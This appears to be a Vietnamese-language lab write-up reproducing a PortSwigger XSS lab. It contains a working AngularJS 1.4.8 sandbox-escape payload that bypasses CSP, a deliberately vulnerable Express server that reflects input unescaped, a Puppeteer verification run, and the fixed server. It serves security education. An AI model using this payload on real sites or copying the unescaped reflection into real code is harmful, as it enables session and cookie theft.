# Lab: Reflected XSS với AngularJS sandbox escape và CSP (Bản tiếng Việt)

> **PortSwigger Web Security Academy — EXPERT** · tái hiện white-box (Node.js/Express + Docker)
>
> **URL lab gốc:** https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp
> **Mục tiêu:** thực hiện một cuộc tấn công reflected XSS vượt qua cả CSP lẫn AngularJS expression sandbox, rồi gọi `alert(document.cookie)`.

Tái hiện white-box: thay vì click mù, bạn đọc đúng source làm lab này có thể giải được, lần theo luồng dữ liệu, móc nối reflected XSS với AngularJS sandbox escape, rồi tái hiện chính xác giải pháp chính thức trên container của bạn.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Chạy gì |
|---|---|---|
| `lab` | http://localhost:5000 | **Server lỗi** (`server.js`) — tấn công vào đây |
| `lab-secure` | http://localhost:5001 | **Server đã fix** (`secure-server.js`) — so sánh để thấy điểm khác biệt |

Không có Docker? `npm install && npm start` (Node >= 18).

```bash
# Build lại sau khi sửa code
docker compose up --build -d
# Xem logs
docker compose logs -f lab
```

---

## 2. Thử thách

Ứng dụng là một trang tìm kiếm xây bằng **AngularJS 1.4.8**. Từ khoá tìm kiếm được reflect vào response — và việc reflect là **không encode**, nên đây là một reflected XSS điển hình:

```
GET /?search=<input id=x ng-focus=...>
→ <div><input id=x ng-focus=...></div>
```

Có hai lớp phòng thủ:

1. **CSP**: `Content-Security-Policy: script-src 'self'` — chặn thẻ `<script>` inline và inline event handler (`onclick=`, `onerror=`, v.v.).
2. **AngularJS sandbox**: AngularJS 1.4.x đi kèm một expression sandbox ngăn các Angular expression truy cập đối tượng `window` toàn cục.

Không lớp nào đủ một mình:

- CSP chặn `<script>` và `onerror=`, nhưng **không** chặn các AngularJS directive như `ng-focus`, `ng-click`, v.v. Đó là các thuộc tính HTML tuỳ chỉnh do thư viện AngularJS xử lý (load từ `'self'`).
- AngularJS sandbox chặn truy cập trực tiếp `window` trong expression, nhưng `orderBy` filter kết hợp với `$event.composedPath()` cung cấp một đường vòng gián tiếp đến `window`.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — xác nhận reflection

```
http://localhost:5000/?search=<b>hello</b>
```

Thẻ `<b>` được render đậm — tham số `search` được reflect dưới dạng HTML thô.

### Bước 2 — xác nhận CSP chặn inline script và event handler

```
http://localhost:5000/?search=<script>alert(1)</script>
```

Không có gì xảy ra. Mở DevTools → Console, bạn sẽ thấy:

```
Refused to execute inline script because it violates the following
Content Security Policy directive: "script-src 'self'".
```

Thử event handler:

```
http://localhost:5000/?search=<img src=1 onerror=alert(1)>
```

Cũng bị chặn — inline event handler thuộc `script-src-attr`, fallback về `script-src 'self'`.

### Bước 3 — payload AngularJS sandbox escape

Solution chính thức dùng một AngularJS directive (`ng-focus`) — **không phải** inline event handler — nên CSP không chặn:

```
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```

URL đầy đủ (kèm fragment `#x` để tự động focus phần tử):

```
http://localhost:5000/?search=%3Cinput%20id%3Dx%20ng-focus%3D%24event.composedPath()%7CorderBy%3A%27%28z%3Dalert%29%28document.cookie%29%27%3E#x
```

**Tham số search đã decode:**

```
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```

### Bước 4 — cơ chế hoạt động

1. Tham số `search` được reflect thành HTML: `<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>`
2. Fragment `#x` trong URL khiến trình duyệt tự động focus phần tử có `id="x"`
3. `ng-focus` là một AngularJS directive — CSP **KHÔNG** chặn (nó không phải `<script>`, không phải inline event handler)
4. Khi input nhận focus, AngularJS đánh giá expression: `$event.composedPath()|orderBy:'(z=alert)(document.cookie)'`
5. `$event.composedPath()` là API riêng của Chrome trả về mảng các phần tử DOM trong đường dẫn lan truyền sự kiện. **Phần tử cuối** của mảng này là đối tượng `window`
6. `orderBy` filter duyệt qua mảng này. Với mỗi phần tử, nó gọi hàm predicate đã parse với phần tử đó làm scope
7. Predicate là chuỗi `'(z=alert)(document.cookie)'` — `orderBy` gọi `$parse('(z=alert)(document.cookie)')` để tạo hàm
8. AngularJS sandbox thông thường chặn truy cập `window`, nhưng ở đây scope **CHÍNH LÀ** `window` (được `orderBy` truyền vào từ duyệt `composedPath`), và expression `(z=alert)(document.cookie)` gán `alert` vào `z` trong window scope, rồi gọi nó: `z(document.cookie)` = `alert(document.cookie)`
9. Kiểm tra window của sandbox bị vượt qua vì truy cập là **gián tiếp** (thông qua `orderBy` filter duyệt `composedPath` có chứa `window`)
10. `alert(document.cookie)` chạy → đạt XSS, vượt CSP, thoát sandbox

> **Lưu ý:** `composedPath()` chỉ có trên Chrome/Chromium. Lab hoạt động trên Chrome và headless Chromium (Puppeteer). Firefox không hỗ trợ `composedPath()` trên event theo cùng cách.

---

## 4. White-box: code lỗ hổng

Mọi thứ nằm trong [`server.js`](server.js):

```js
app.get('/', (req, res) => {
    const search = req.query.search || '';

    // CSP: chặn inline script và inline event handler,
    // nhưng AngularJS directive (ng-focus, ng-click) KHÔNG bị chặn.
    res.setHeader('Content-Security-Policy', "script-src 'self'");

    // Cookie không httpOnly để alert(document.cookie) hiển thị được gì đó.
    res.cookie('session', 'test-session-token-12345', { httpOnly: false });

    // LỖ HỔNG: search được reflect dưới dạng HTML THÔ — không escape.
    const html = `<!DOCTYPE html>
<html>
<head><script src="/angular.min.js"></script></head>
<body>
  <div ng-app="">
    <div>${search}</div>
  </div>
</body>
</html>`;
    res.send(html);
});
```

**Luồng dữ liệu của cuộc tấn công:**

```
URL của attacker
   │  ?search=<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x
   ▼
GET /
   └─ search ──► reflect thô vào <div>${search}</div>  (XSS sink)
                    │
                    ▼
         trình duyệt render: <input id=x ng-focus=...>
                    │
                    ▼
         fragment #x → trình duyệt tự động focus input
                    │
                    ▼
         ng-focus fire → AngularJS đánh giá:
           $event.composedPath() | orderBy : '(z=alert)(document.cookie)'
                    │
                    ▼
         composedPath() trả về [input, div, body, html, document, window]
                    │
                    ▼
         orderBy duyệt; với window (phần tử cuối):
           scope = window
           expression = (z=alert)(document.cookie)
           → z = window.alert
           → z(document.cookie) → alert(document.cookie)  ← CHẠY
```

---

## 5. Tìm hiểu sâu về AngularJS sandbox

AngularJS 1.2–1.5 có một **expression sandbox** được thiết kế để ngăn các Angular expression truy cập global scope. Sandbox kiểm tra mọi truy cập thuộc tính và lời gọi hàm theo một blocklist các thuộc tính nguy hiểm (`__proto__`, `constructor`, v.v.) và ngăn không cho đến được `window`.

Sandbox escape trong lab này khai thác một **lỗi logic** trong cách `orderBy` filter hoạt động:

- `orderBy` nhận một mảng và một chuỗi predicate expression
- Nó gọi `$parse(predicate)` để tạo hàm từ chuỗi
- Với mỗi phần tử trong mảng, nó gọi hàm đó với **chính phần tử đó làm scope**
- Sandbox thông thường ngăn expression truy cập `window`, nhưng ở đây scope CHÍNH LÀ `window` — được `orderBy` truyền vào từ duyệt mảng `composedPath()`
- Predicate `(z=alert)(document.cookie)` đầu tiên gán `alert` vào biến `z` (resolve thành `window.alert` vì scope là `window`), rồi gọi nó

Sandbox không phát hiện được vì nó thấy một phép gán thuộc tính và lời gọi hàm thông thường trên đối tượng scope — nó không thể biết scope tình cờ chính là `window`.

> **Lưu ý về version:** Exploit này hoạt động trên AngularJS **1.4.8** (version được pin trong lab này). Trên AngularJS 1.5.0+ sandbox được siết chặt hơn và chặn pattern `(z=alert)(document.cookie)` bằng `[$parse:isecdom]`. Nghiên cứu của Gareth Heyes ghi nhận một cách bypass khác cho 1.5.x dùng `$event.path` thay vì `$event.composedPath()`, nhưng solution chính thức của PortSwigger dùng `composedPath()` hoạt động trên 1.4.x.

**AngularJS 1.6+ đã gỡ bỏ hoàn toàn sandbox.** Từ 1.6+, expression được đánh giá bằng `Function` constructor, nghĩa là không còn sandbox để thoát — nhưng cũng không còn lớp bảo vệ sandbox. Server secure trong lab này dùng AngularJS 1.7.9 làm lớp phòng thủ thứ hai.

---

## 6. Xác minh bằng Puppeteer

Script `tests/verify.js` dùng Puppeteer (headless Chromium) để tự động hoá toàn bộ quá trình xác minh:

```bash
cd tests
npm install
node verify.js
```

Kết quả mong đợi:

```
=== Lab: Reflected XSS with AngularJS sandbox escape and CSP (EXPERT) ===
Using Puppeteer (headless Chrome) for browser-accurate testing

=== Testing VULNERABLE server (port 5000) ===
[OK]   alert() was called on vulnerable server -- message="session=test-session-token-12345"
[OK]   alert message contains document.cookie value
[OK]   CSP header is present -- script-src 'self'
[OK]   CSP is script-src 'self'
[OK]   Exploit payload is reflected in HTML

=== Testing SECURE server (port 5001) ===
[OK]   alert() was NOT called on secure server
[OK]   Search param is HTML-escaped on secure server

=== Testing NORMAL page (no exploit) ===
[OK]   No alert on normal page
[OK]   Page title is "Search"

========================================
RESULT: SOLVED (9 passed, 0 failed)
========================================
```

---

## 7. Các bản fix ([`secure-server.js`](secure-server.js))

Bản secure (port **5001**) áp dụng hai fix:

```js
// FIX #1 — HTML-escape tham số search trước khi reflect
function escapeHtml(value) {
    return String(value)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#39;');
}

app.get('/', (req, res) => {
    const search = escapeHtml(req.query.search || '');
    // ...
});

// FIX #2 (phòng thủ theo chiều sâu) — serve AngularJS 1.7.9 (đã gỡ sandbox)
app.get('/angular.min.js', (req, res) => {
    res.sendFile(path.join(__dirname, 'angular-secure.min.js'));
});
```

| Input tấn công | Vulnerable (5000) | Fixed (5001) |
|---|---|---|
| `?search=<input id=x ng-focus=...>#x` | **alert chạy** | reflect thành text `&lt;input ...&gt;` |
| `?search=<script>alert(1)</script>` | bị CSP chặn | bị CSP chặn + escape |
| `?search=<img src=1 onerror=alert(1)>` | bị CSP chặn | bị CSP chặn + escape |

---

## 8. Checklist học tập

- [ ] Giải thích tại sao `<script>` và `<img onerror>` bị CSP chặn.
- [ ] Giải thích tại sao `ng-focus` **KHÔNG** bị CSP chặn.
- [ ] Giải thích `$event.composedPath()` cung cấp quyền truy cập đối tượng `window` như thế nào.
- [ ] Giải thích `orderBy` filter duyệt mảng `composedPath()` và truyền `window` làm scope như thế nào.
- [ ] Giải thích `(z=alert)(document.cookie)` vượt AngularJS sandbox như thế nào.
- [ ] Giải thích tại sao lab này chỉ hoạt động trên Chrome (composedPath là API riêng của Chrome).
- [ ] Tái hiện URL solution chính thức trên `localhost:5000`.
- [ ] Giải thích các bản fix: HTML-escaping + nâng cấp AngularJS.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Reflected XSS with AngularJS sandbox escape and CSP](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp).*
